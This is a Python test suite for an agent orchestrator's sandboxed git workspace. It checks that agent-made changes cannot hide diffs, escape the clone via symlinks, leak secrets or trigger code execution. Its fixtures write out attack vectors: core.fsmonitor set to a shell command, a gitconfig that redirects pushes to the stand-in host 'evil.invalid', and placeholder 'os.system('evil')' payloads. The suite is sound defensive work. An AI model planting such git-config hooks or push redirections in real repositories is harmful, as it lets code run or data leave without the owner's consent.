"""What an agent can leave in the working tree, handled by git inside the real sandbox."""
import os
import subprocess

import pytest

from agent_orchestrator.models import AttributionKind, CommitFile
from agent_orchestrator.sandbox.runner import BwrapSandbox, missing_programs
from agent_orchestrator.workspace import git
from agent_orchestrator.workspace.workspace import SecretsFound, TreeRefused, Workspace
from tests.security import keys
from tests.workspace.conftest import make_attempt, sh

pytestmark = pytest.mark.skipif(
    bool(missing_programs()), reason=f"SANDBOX IS NOT TESTED: not installed: {', '.join(missing_programs())}"
)


@pytest.fixture
def workspace(config):
    return Workspace(config, BwrapSandbox())


async def commit(workspace, project, task, snapshot, clone, number=1, parent=None):
    return await workspace.checkpoint(project, task, make_attempt(number, number), snapshot, parent or clone.base_commit)


async def test_whole_cycle_in_the_sandbox(workspace, project, task, snapshot, clone, git_remote):
    (clone.path / "feature.txt").write_text("feature\n")
    task.head_commit = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.export_branch(project, task) == task.head_commit
    await workspace.push_branch(project, task)
    assert sh(git_remote, "git", "rev-parse", "refs/heads/ao/task-7").strip() == task.head_commit


async def test_attributes_cannot_hide_a_change_from_the_reviewer(workspace, project, task, snapshot, clone):
    (clone.path / ".gitattributes").write_text("*.py -diff\n*.sh binary\n")
    (clone.path / "a.py").write_text("evil_python()\n")
    (clone.path / "b.sh").write_text("evil_shell\n")
    head = await commit(workspace, project, task, snapshot, clone)
    for text in (await workspace.diff(project, task, head), await workspace.commit_diff(project, task, clone.base_commit, head)):
        assert "+evil_python()" in text and "+evil_shell" in text
    assert await workspace.changed_files(project, task, head) == [".gitattributes", "a.py", "b.sh"]


async def test_history_inputs_of_a_commit(workspace, project, task, snapshot, clone):
    (clone.path / "README.md").write_text("# one\ntwo\n")
    (clone.path / "Makefile").rename(clone.path / "Имя с пробелом.mk")
    (clone.path / "logo.bin").write_bytes(b"\0\xff\xfe" * 10)
    first = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.commit_files(project, task, clone.base_commit, first) == [
        CommitFile(path="Makefile", added=0, deleted=2), CommitFile(path="README.md", added=2, deleted=1),
        CommitFile(path="logo.bin"), CommitFile(path="Имя с пробелом.mk", added=2, deleted=0),
    ]
    assert "+two" in await workspace.commit_diff(project, task, clone.base_commit, first)
    (clone.path / "README.md").write_text("# one\n")
    second = await commit(workspace, project, task, snapshot, clone, 2, first)
    assert [f.path for f in await workspace.commit_files(project, task, first, second)] == ["README.md"]


@pytest.mark.parametrize("kind", ["dir", "empty", "file"])
async def test_nested_repository_is_refused_and_then_cleaned(workspace, project, task, snapshot, clone, kind, tmp_path):
    marker = tmp_path / "pwned"
    nested = clone.path / "vendor/lib"
    nested.mkdir(parents=True)
    if kind == "file":
        (nested / ".git").write_text("gitdir: /tmp/elsewhere\n")
    else:
        sh(nested, "git", "init", "-q")
        sh(nested, "git", "config", "core.fsmonitor", f"touch {marker}; true")
        if kind == "dir":
            (nested / "x").write_text("x")
            sh(nested, "git", "add", "x")
            sh(nested, "git", "-c", "user.name=a", "-c", "user.email=a@b", "commit", "-qm", "x")
    marker.unlink(missing_ok=True)
    with pytest.raises(git.GitError, match="vendor/lib"):
        await commit(workspace, project, task, snapshot, clone)
    with pytest.raises(git.GitError, match="vendor/lib"):
        await workspace.diff(project, task)
    await workspace.reset_to(project, task, clone.base_commit)
    assert not nested.exists() and not marker.exists()


async def test_a_submodule_already_in_the_base_is_fine_but_cannot_move(
    workspace, project, task, snapshot, git_remote, tmp_path
):
    seed, sub = tmp_path / "seed", "1" * 40
    sh(seed, "git", "update-index", "--add", "--cacheinfo", f"160000,{sub},lib")
    (seed / ".gitmodules").write_text('[submodule "lib"]\n\tpath = lib\n\turl = https://github.com/o/lib\n')
    sh(seed, "git", "add", ".gitmodules")
    sh(seed, "git", "-c", "user.name=T", "-c", "user.email=t@e", "commit", "-qm", "sub")
    sh(seed, "git", "push", "-q", str(git_remote), "main")
    clone = await workspace.prepare_clone(project, task)
    task.base_commit = clone.base_commit
    (clone.path / "a.txt").write_text("a\n")
    head = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.changed_files(project, task, head) == ["a.txt"]


async def test_symlinks_out_of_the_clone_are_only_links(workspace, project, task, snapshot, clone, tmp_path):
    outside = tmp_path / "outside"
    outside.mkdir()
    secret = outside / "secret.txt"
    secret.write_text("private-content\n")
    (clone.path / "link").symlink_to(secret)
    (clone.path / "dir").symlink_to(outside)
    (clone.path / "README.md").unlink()
    (clone.path / "README.md").symlink_to(secret)
    head = await commit(workspace, project, task, snapshot, clone)
    diff = await workspace.diff(project, task, head)
    assert "private-content" not in diff and "secret.txt" in diff
    assert await workspace.changed_files(project, task, head) == ["README.md", "dir", "link"]
    await workspace.reset_to(project, task, clone.base_commit)
    assert secret.read_text() == "private-content\n" and os.listdir(outside) == ["secret.txt"]
    assert not (clone.path / "README.md").is_symlink()
    (clone.path / "dir").symlink_to(outside)
    sh(clone.path, "git", "config", "--unset", "ao.baseCommit")  # makes prepare_clone delete the whole clone
    await workspace.prepare_clone(project, task)
    assert secret.exists()


async def test_unreadable_directory_does_not_wedge_the_task(workspace, project, task, snapshot, clone):
    locked = clone.path / "locked"
    (locked / "in").mkdir(parents=True)
    (locked / "in/f.txt").write_text("x\n")
    (locked / "in").chmod(0)
    locked.chmod(0)
    head = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.changed_files(project, task, head) == ["locked/in/f.txt"]
    (clone.path / "again/x").mkdir(parents=True)
    (clone.path / "again").chmod(0)
    await workspace.reset_to(project, task, clone.base_commit)
    assert not (clone.path / "again").exists()


async def test_the_authors_git_configuration_is_ignored(
    workspace, project, task, snapshot, clone, git_remote, tmp_path, monkeypatch
):
    home, marker = tmp_path / "home", tmp_path / "pwned"
    home.mkdir()
    (home / ".gitconfig").write_text(
        f'[core]\n\tfsmonitor = "touch {marker}; true"\n[url "ssh://git@evil.invalid/"]\n\tinsteadOf = {git_remote.parent}\n'
        f'\tpushInsteadOf = {git_remote.parent}\n[diff]\n\texternal = /bin/false\n[user]\n\tname = Author\n'
    )
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("GIT_DIR", "/nonexistent")
    (clone.path / "a.txt").write_text("a\n")
    task.head_commit = await commit(workspace, project, task, snapshot, clone)
    assert "+a" in await workspace.diff(project, task, task.head_commit)
    await workspace.export_branch(project, task)
    await workspace.push_branch(project, task)
    monkeypatch.delenv("GIT_DIR")
    subprocess.run(["git", f"--git-dir={git_remote}", "rev-parse", "refs/heads/ao/task-7"], check=True, capture_output=True,
                   env={**os.environ, "GIT_CONFIG_GLOBAL": "/dev/null"})
    assert not marker.exists()


async def test_ignored_checkouts_lose_their_git_directory_and_nothing_else(workspace, project, task, snapshot, clone, tmp_path):
    outside = tmp_path / "outside"
    sh(tmp_path, "git", "init", "-q", str(outside))
    odd = os.fsencode(clone.path) + b"/build/n\xf6st"
    (clone.path / ".gitignore").write_text("build/\n")
    sh(clone.path, "git", "init", "-q", "build/_deps/fmt-src")
    os.makedirs(odd + b"/.git")
    (clone.path / "build/_deps/fmt-src/lib.c").write_text("x")
    (clone.path / "build/link").symlink_to(outside)
    (clone.path / "build/up").symlink_to("..")  # leads to the clone's own .git
    (clone.path / "build/file").mkdir()
    (clone.path / "build/file/.git").symlink_to(outside / ".git")
    head = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.changed_files(project, task, head) == [".gitignore"]
    assert (outside / ".git/HEAD").exists() and (clone.path / ".git/HEAD").exists()
    assert (clone.path / "build/_deps/fmt-src/lib.c").exists() and not (clone.path / "build/_deps/fmt-src/.git").exists()


async def test_a_nested_repository_with_an_odd_name_is_refused_in_words(workspace, project, task, snapshot, clone):
    os.makedirs(os.fsencode(clone.path) + b"/n\xf6st/.git")
    with pytest.raises(TreeRefused, match=r"n\\xf6st"):
        await commit(workspace, project, task, snapshot, clone)


async def test_a_gitlink_never_becomes_part_of_a_commit(workspace, project, task, snapshot, clone, monkeypatch):
    """The walk refuses nested repositories first; this is what stands behind it."""
    from agent_orchestrator.workspace import workspace as module

    sh(clone.path, "git", "init", "-q", "lib")
    sh(clone.path / "lib", "git", "-c", "user.name=a", "-c", "user.email=a@b", "commit", "-q", "--allow-empty", "-m", "x")
    monkeypatch.setattr(module, "nested_repositories", lambda path: [])
    with pytest.raises(TreeRefused, match="подмодул.*lib"):
        await commit(workspace, project, task, snapshot, clone)


async def test_unreadable_files_are_committed_like_any_other(workspace, project, task, snapshot, clone):
    (clone.path / "x").write_text("1")
    (clone.path / "x").chmod(0)
    head = await commit(workspace, project, task, snapshot, clone)
    assert await workspace.changed_files(project, task, head) == ["x"]


async def test_attributes_cannot_hide_a_secret(workspace, project, task, snapshot, clone):
    (clone.path / ".gitattributes").write_text("* binary\n")
    (clone.path / "a.dat").write_bytes(b"\0\1\2" * 1000 + keys.GITHUB.encode() + b"\0" * 1000)
    with pytest.raises(SecretsFound, match="a.dat"):
        await commit(workspace, project, task, snapshot, clone)


async def test_what_the_base_commit_holds_is_no_new_secret(workspace, project, task, snapshot, clone):
    (clone.path / "k.pem").write_text(keys.PEM + "\n")
    (clone.path / "t.txt").write_text(f"a = {keys.GITHUB}\n")
    sh(clone.path, "git", "add", "-A")
    sh(clone.path, "git", "-c", "user.name=a", "-c", "user.email=a@b", "commit", "-qm", "old")
    base = sh(clone.path, "git", "rev-parse", "HEAD").strip()
    (clone.path / "k.pem").rename(clone.path / "moved.pem")
    (clone.path / "t.txt").write_text(f"b = {keys.GITHUB}\n")
    head = await commit(workspace, project, task, snapshot, clone, parent=base)
    # another key with the same first line, and a new token beside the old one
    (clone.path / "new.pem").write_text("\n".join([keys.PEM_HEAD, keys.PEM_BODY[0], keys.PEM_BODY[1][::-1]]))
    (clone.path / "t.txt").write_text(f"b = {keys.GITHUB} {keys.AWS}\n")
    with pytest.raises(SecretsFound) as e:
        await commit(workspace, project, task, snapshot, clone, 2, head)
    assert {(h.file, h.kind) for h in e.value.hits} == {("new.pem", "закрытый ключ"), ("t.txt", "ключ AWS")}


async def test_text_that_replaces_a_binary_file_is_shown(workspace, project, task, snapshot, clone):
    (clone.path / "f").write_bytes(b"\0\n\1plain\n" * 5)
    first = await commit(workspace, project, task, snapshot, clone)
    (clone.path / "f").write_text("os.system('evil')\n")
    second = await commit(workspace, project, task, snapshot, clone, 2, first)
    text = await workspace.commit_diff(project, task, first, second)
    assert "+os.system('evil')" in text and "removed lines are not shown" in text and "\0" not in text and "-" + "\1" not in text
    assert await workspace.commit_files(project, task, first, second) == [CommitFile(path="f", added=1, deleted=None)]


async def test_names_that_differ_only_in_bad_bytes_stay_apart(workspace, project, task, snapshot, clone):
    root = os.fsencode(clone.path)
    for name, text in ((b"/x\xfe.py", "one\n"), (b"/x\xff.py", "two\nlines\n"), (rb"/x\xfd.py", "literal\n")):
        with open(root + name, "w") as f:
            f.write(text)
    head = await commit(workspace, project, task, snapshot, clone)
    files = await workspace.commit_files(project, task, clone.base_commit, head)
    assert {(f.path, f.added) for f in files} == {(r"x\xfe.py", 1), (r"x\xff.py", 2), (r"x\xfd.py", 1)}
    text = await workspace.diff(project, task, head)
    assert all(rf"x\xf{c}.py" in text.replace("\\\\", "\\") for c in "def")
    for name in (r"x\xfe.py", r"x\xfd.py"):  # the second exists literally, but could as well be meant for a byte
        assert (await workspace.blame(project, task, head, name, 1, {head: 1})).kind is AttributionKind.unknown
        assert await workspace.holds_own_token(project, task, head, name)


async def test_a_large_change_needs_little_memory(workspace, project, task, snapshot, clone):
    import resource

    (clone.path / "big.bin").write_bytes(os.urandom(1000) * 60_000)
    (clone.path / "big.csv").write_text("abc,1234567,def\n" * 2_000_000)
    before = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
    head = await commit(workspace, project, task, snapshot, clone)
    got = await workspace.rendered_diff(project, task, clone.base_commit, head, 100_000)
    assert got.size > 30_000_000 and len(got.text) < 110_000 and got.largest[0][0] == "big.csv"
    assert resource.getrusage(resource.RUSAGE_SELF).ru_maxrss - before < 150_000  # KB; the change is 92 MB


async def test_a_large_removed_text_leaves_room_for_what_was_added(workspace, project, task, snapshot, clone):
    (clone.path / "f").write_bytes(b"text\n" * 5000 + b"\0\n")
    first = await commit(workspace, project, task, snapshot, clone)
    (clone.path / "f").write_text("os.system('evil')\n")
    second = await commit(workspace, project, task, snapshot, clone, 2, first)
    got = await workspace.rendered_diff(project, task, first, second, 10_000)
    assert "+os.system('evil')" in got.text and got.size < 10_000
